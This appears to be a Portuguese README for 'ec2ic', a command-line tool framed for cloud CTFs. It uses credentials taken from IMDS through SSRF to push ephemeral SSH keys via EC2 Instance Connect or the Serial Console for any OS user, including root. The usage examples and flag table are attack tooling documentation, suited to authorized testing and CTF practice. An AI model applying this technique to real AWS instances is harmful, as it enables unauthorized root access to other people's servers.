# ec2ic — EC2 Instance Connect: envia uma chave SSH efêmera via SendSSHPublicKey (SigV4) com credenciais do IMDS para entrar por SSH na instância

Vetor clássico de CTF em nuvem: um SSRF entrega credenciais temporárias do
IMDS; se o papel tiver `ec2-instance-connect:SendSSHPublicKey`, dá para
empurrar uma chave para QUALQUER usuário do SO (incl. root) e entrar por SSH
pelos ~60s de validade — desde que o sshd use o AuthorizedKeysCommand da
ec2-instance-connect (padrão nas AMIs Ubuntu/Amazon Linux).

Sem dependências externas (SigV4 à mão, igual ao s3cli).

## Uso

```bash
# empurra uma chave pública para o usuário do SO e entra por SSH (~60s de validade)
ec2ic -i i-0ca1b6e4603d81ac6 -u ubuntu -az us-east-1a -pub id.pub
ec2ic -i <instance-id> -u root -az <az> -pubkey "ssh-ed25519 AAAA..." -json

# usa o EC2 Serial Console em vez do Instance Connect SSH
ec2ic -i <instance-id> -u root -az <az> -pub id.pub -serial
```

| flag | o que faz |
|---|---|
| `-i` | instance-id alvo |
| `-u` | usuário do SO (ex.: `ubuntu`, `ec2-user`, `root`) |
| `-az` | availability zone da instância |
| `-pub` / `-pubkey` | chave pública SSH por arquivo ou literal |
| `-serial` | usa `SendSerialConsoleSSHPublicKey` (Serial Console) em vez do SSH |
| `-key` / `-secret` / `-token` | credenciais (ou as variáveis `AWS_*`) |
| `-json` | saída NDJSON |
